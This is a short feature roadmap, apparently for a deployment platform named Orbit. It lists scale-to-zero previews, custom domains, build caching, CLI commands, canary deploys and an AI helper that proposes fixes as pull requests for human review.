- **Scale to zero:** stop idle preview apps after 30 minutes and wake them on the first request.
- **Custom domains:** with an HTTP-01 certificate per domain and a DNS verification flow.
- **Build cache sharing** between branches of the same project, with measured speed-ups.
- **A Orbit CLI:** `orbit deploy`, `orbit logs -f`, `orbit rollback`.
- **Doctor proposes a pull request:** the AI opens a PR with its suggested fix (human review
  required).
- **A second node:** separate build and app nodes, with node affinity.
- **Canary deploys:** send 10% of traffic to the new version, compare error rates, then promote.
